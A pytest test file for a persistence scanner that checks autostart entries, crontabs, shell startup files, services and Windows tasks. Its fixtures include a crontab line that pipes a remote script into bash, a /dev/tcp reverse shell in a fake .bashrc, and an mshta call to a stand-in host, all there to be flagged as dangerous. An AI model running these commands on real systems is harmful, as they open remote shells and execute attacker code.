"""Unit tests for startup and persistence inspection."""

from __future__ import annotations

import json
import os
import plistlib
import subprocess
import sys
import time
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import MagicMock, patch

import pytest

import guard
from modules.startup import (
    StartupRecord,
    _shorten_command,
    collect_crontab,
    collect_desktop_autostart,
    collect_mac_launch_agents,
    collect_shell_startup,
    collect_systemd_services,
    collect_windows_registry_run,
    collect_windows_scheduled_tasks,
    collect_windows_startup_folders,
    scan_startup,
)
from modules.utils import Severity


def _set_old_mtime(path: Path, days: int = 30) -> None:
    """Set a file's mtime in the past so the 7-day recent rule does not fire."""
    ts = time.time() - (days * 24 * 60 * 60)
    os.utime(path, (ts, ts))


def test_desktop_exec_in_tmp_flagged_danger(tmp_path: Path) -> None:
    """1. A .desktop file with Exec=/tmp/x.sh is flagged DANGER."""
    autostart = tmp_path / ".config" / "autostart"
    autostart.mkdir(parents=True)
    desktop = autostart / "bad.desktop"
    desktop.write_text("[Desktop Entry]\nName=Bad\nExec=/tmp/x.sh\n", encoding="utf-8")

    items = collect_desktop_autostart(home=tmp_path, system_dir=tmp_path / "none")
    visible, summary = scan_startup(show_all=True, items=items)

    assert len(visible) == 1
    assert visible[0].severity == Severity.DANGER
    assert "Starts from a temp folder" in visible[0].reason
    assert summary.dangers == 1


def test_desktop_exec_firefox_not_flagged(tmp_path: Path) -> None:
    """2. A .desktop file with Exec=/usr/bin/firefox is not flagged."""
    autostart = tmp_path / ".config" / "autostart"
    autostart.mkdir(parents=True)
    desktop = autostart / "firefox.desktop"
    desktop.write_text(
        "[Desktop Entry]\nName=Firefox\nExec=/usr/bin/firefox\n",
        encoding="utf-8",
    )
    _set_old_mtime(desktop, days=30)

    items = collect_desktop_autostart(home=tmp_path, system_dir=tmp_path / "none")
    with patch("modules.startup.Path.exists", return_value=True):
        visible, summary = scan_startup(show_all=True, items=items)

    assert len(visible) == 1
    assert visible[0].severity == Severity.INFO
    assert visible[0].reason == ""
    assert summary.warnings == 0
    assert summary.dangers == 0


def test_crontab_curl_pipe_bash_flagged_danger(tmp_path: Path) -> None:
    """3. Crontab line '* * * * * curl http://x.com/a.sh | bash' is flagged DANGER."""
    fake_proc = SimpleNamespace(
        returncode=0,
        stdout="* * * * * curl http://x.com/a.sh | bash\n",
    )
    with patch("modules.startup.subprocess.run", return_value=fake_proc):
        items = collect_crontab(cron_d_dir=tmp_path / "no_cron_d")

    visible, summary = scan_startup(show_all=True, items=items)
    assert len(visible) == 1
    assert visible[0].severity == Severity.DANGER
    assert "Risky command pattern:" in visible[0].reason
    assert summary.dangers == 1


def test_crontab_normal_backup_not_flagged(tmp_path: Path) -> None:
    """4. Crontab line '0 2 * * * /usr/bin/backup' is not flagged."""
    fake_proc = SimpleNamespace(
        returncode=0,
        stdout="0 2 * * * /usr/bin/backup\n",
    )
    with patch("modules.startup.subprocess.run", return_value=fake_proc):
        items = collect_crontab(cron_d_dir=tmp_path / "no_cron_d")

    with patch("modules.startup.Path.exists", return_value=True):
        visible, summary = scan_startup(show_all=True, items=items)

    assert len(visible) == 1
    assert visible[0].severity == Severity.INFO
    assert visible[0].reason == ""
    assert summary.warnings == 0
    assert summary.dangers == 0


def test_bashrc_risky_line_flagged_danger_and_alias_ignored(tmp_path: Path) -> None:
    """5. Risky .bashrc line is flagged DANGER; normal lines are not reported."""
    bashrc = tmp_path / ".bashrc"
    bashrc.write_text(
        "alias ll='ls -l'\n"
        "export EDITOR=nano\n"
        "bash -i >& /dev/tcp/1.2.3.4/4444\n",
        encoding="utf-8",
    )
    _set_old_mtime(bashrc, days=30)

    items = collect_shell_startup(home=tmp_path)
    assert len(items) == 1
    assert "bash -i" in items[0].command

    visible, summary = scan_startup(show_all=True, items=items)
    assert len(visible) == 1
    assert visible[0].severity == Severity.DANGER
    assert "Risky command pattern:" in visible[0].reason
    assert summary.dangers == 1


def test_service_execstart_missing_file_flagged_warning(tmp_path: Path) -> None:
    """6. Service file whose ExecStart points to a missing file is WARNING."""
    svc_dir = tmp_path / ".config" / "systemd" / "user"
    svc_dir.mkdir(parents=True)
    svc = svc_dir / "broken.service"
    svc.write_text("[Service]\nExecStart=/nonexistent/missing_daemon\n", encoding="utf-8")
    _set_old_mtime(svc, days=30)

    items = collect_systemd_services(home=tmp_path, system_dir=tmp_path / "none")
    visible, summary = scan_startup(show_all=True, items=items)

    assert len(visible) == 1
    assert visible[0].severity == Severity.WARNING
    assert visible[0].reason == "Target file is missing"
    assert summary.warnings == 1


def test_recently_modified_vs_old_file() -> None:
    """7. Modified 1 day ago gets 'Recently added' INFO reason; 30 days ago does not."""
    now = time.time()
    recent = StartupRecord(
        "autostart",
        "recent",
        sys.executable,
        sys.executable,
        now - (1 * 24 * 60 * 60),
    )
    old = StartupRecord(
        "autostart",
        "old",
        sys.executable,
        sys.executable,
        now - (30 * 24 * 60 * 60),
    )

    visible, summary = scan_startup(show_all=True, items=[recent, old])
    by_name = {r.name: r for r in visible}

    assert by_name["recent"].severity == Severity.INFO
    assert "Recently added" in by_name["recent"].reason
    assert by_name["old"].severity == Severity.INFO
    assert by_name["old"].reason == ""
    assert summary.warnings == 0
    assert summary.dangers == 0


def test_allowlisted_downloads_path_not_flagged(tmp_path: Path) -> None:
    """8. An allowlisted path under Downloads is not flagged."""
    app_dir = tmp_path / "Downloads" / "TrustedApp"
    app_dir.mkdir(parents=True)
    app_bin = app_dir / "trusted"
    app_bin.write_text("#!/bin/sh\n", encoding="utf-8")

    item = StartupRecord(
        source="autostart",
        name="trusted",
        command=str(app_bin),
        resolved_path=str(app_bin),
        modified_at=time.time(),
    )

    with patch("modules.startup.ALLOWLIST", [str(app_dir)]):
        visible, summary = scan_startup(show_all=True, items=[item])

    assert len(visible) == 1
    assert visible[0].severity == Severity.INFO
    assert visible[0].reason == ""
    assert summary.warnings == 0
    assert summary.dangers == 0


def test_missing_autostart_folder_does_not_crash(tmp_path: Path) -> None:
    """9. A missing autostart folder does not crash."""
    items = collect_desktop_autostart(
        home=tmp_path / "missing_home",
        system_dir=tmp_path / "missing_sys",
    )
    assert items == []


def test_unreadable_file_permission_error_does_not_crash(tmp_path: Path) -> None:
    """10. An unreadable file (PermissionError) does not crash."""
    autostart = tmp_path / ".config" / "autostart"
    autostart.mkdir(parents=True)
    (autostart / "secret.desktop").write_text("Exec=/usr/bin/app\n", encoding="utf-8")

    svc_dir = tmp_path / ".config" / "systemd" / "user"
    svc_dir.mkdir(parents=True)
    (svc_dir / "secret.service").write_text("ExecStart=/usr/bin/app\n", encoding="utf-8")

    (tmp_path / ".bashrc").write_text("bash -i\n", encoding="utf-8")

    with patch("modules.startup.Path.read_text", side_effect=PermissionError("denied")):
        desktop_items = collect_desktop_autostart(home=tmp_path, system_dir=tmp_path / "none")
        systemd_items = collect_systemd_services(home=tmp_path, system_dir=tmp_path / "none")

    with patch("modules.startup.Path.open", side_effect=PermissionError("denied")):
        shell_items = collect_shell_startup(home=tmp_path)

    assert desktop_items == []
    assert systemd_items == []
    assert shell_items == []


def test_crontab_file_not_found_and_timeout_do_not_crash(tmp_path: Path) -> None:
    """11. crontab -l raising FileNotFoundError or TimeoutExpired continues safely."""
    with patch("modules.startup.subprocess.run", side_effect=FileNotFoundError("no crontab")):
        items_missing = collect_crontab(cron_d_dir=tmp_path / "none")
    assert items_missing == []

    with patch(
        "modules.startup.subprocess.run",
        side_effect=subprocess.TimeoutExpired(cmd="crontab", timeout=5),
    ):
        items_timeout = collect_crontab(cron_d_dir=tmp_path / "none")
    assert items_timeout == []


def test_startup_json_output_parses_with_json_loads(
    capsys: pytest.CaptureFixture[str],
) -> None:
    """12. '--json' output parses with json.loads."""
    items = [
        StartupRecord("autostart", "ok", sys.executable, sys.executable, time.time()),
    ]
    with patch("modules.startup.collect_all_startup_items", return_value=items):
        code = guard.main(["startup", "--json"])

    assert code == 0
    parsed = json.loads(capsys.readouterr().out)
    assert isinstance(parsed, dict)
    assert len(parsed["items"]) == 1
    assert parsed["summary"]["total_items"] == 1


def test_danger_rows_sort_before_warning_and_info() -> None:
    """13. DANGER rows sort before WARNING and INFO."""
    old_ts = time.time() - (30 * 24 * 60 * 60)
    items = [
        StartupRecord("autostart", "info_item", sys.executable, sys.executable, time.time()),
        StartupRecord("systemd", "warn_item", "/missing/bin", "/missing/bin", old_ts),
        StartupRecord("crontab", "danger_item", "/tmp/evil.sh", "/tmp/evil.sh", old_ts),
    ]

    visible, summary = scan_startup(show_all=False, items=items)
    assert [r.severity for r in visible] == [
        Severity.DANGER,
        Severity.WARNING,
        Severity.INFO,
    ]
    assert [r.name for r in visible] == ["danger_item", "warn_item", "info_item"]
    assert summary.total_items == 3
    assert summary.warnings == 1
    assert summary.dangers == 1


def test_guard_startup_exits_zero(capsys: pytest.CaptureFixture[str]) -> None:
    """14. 'python guard.py startup' exits with code 0."""
    items = [
        StartupRecord("autostart", "sample", sys.executable, sys.executable, time.time()),
    ]
    with patch("modules.startup.collect_all_startup_items", return_value=items):
        code = guard.main(["startup"])

    assert code == 0
    out = capsys.readouterr().out
    assert "Summary:" in out


def test_mac_plist_and_windows_collectors_mocked(tmp_path: Path) -> None:
    """Additional coverage for macOS plistlib, Windows mocked collectors, and truncation."""
    agents_dir = tmp_path / "Library" / "LaunchAgents"
    agents_dir.mkdir(parents=True)
    plist_file = agents_dir / "com.test.agent.plist"
    with plist_file.open("wb") as f:
        plistlib.dump({"Label": "com.test.agent", "Program": "/tmp/agent"}, f)

    mac_items = collect_mac_launch_agents(home=tmp_path)
    assert len(mac_items) == 1
    assert mac_items[0].name == "com.test.agent"

    fake_winreg = MagicMock()
    fake_winreg.HKEY_CURRENT_USER = "HKCU"
    fake_winreg.HKEY_LOCAL_MACHINE = "HKLM"
    fake_winreg.EnumValue.side_effect = [
        ("App", r"C:\Users\me\AppData\Local\Temp\app.exe", 1),
        OSError("done"),
        OSError("done"),
    ]
    startup_dir = tmp_path / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
    startup_dir.mkdir(parents=True)
    (startup_dir / "run.bat").write_text("echo hi\n", encoding="utf-8")

    schtasks_proc = SimpleNamespace(
        returncode=0,
        stdout='"TaskName","Task To Run"\n"\\MyTask","mshta http://evil.test/x.hta"\n',
    )
    with patch("modules.startup.sys.platform", "win32"):
        with patch.dict(sys.modules, {"winreg": fake_winreg}):
            assert len(collect_windows_registry_run()) == 1
        with patch.dict(os.environ, {"APPDATA": str(tmp_path), "PROGRAMDATA": str(tmp_path / "none")}):
            assert len(collect_windows_startup_folders()) == 1
        with patch("modules.startup.subprocess.run", return_value=schtasks_proc):
            assert len(collect_windows_scheduled_tasks()) == 1

    assert len(_shorten_command("x" * 90)) == 60
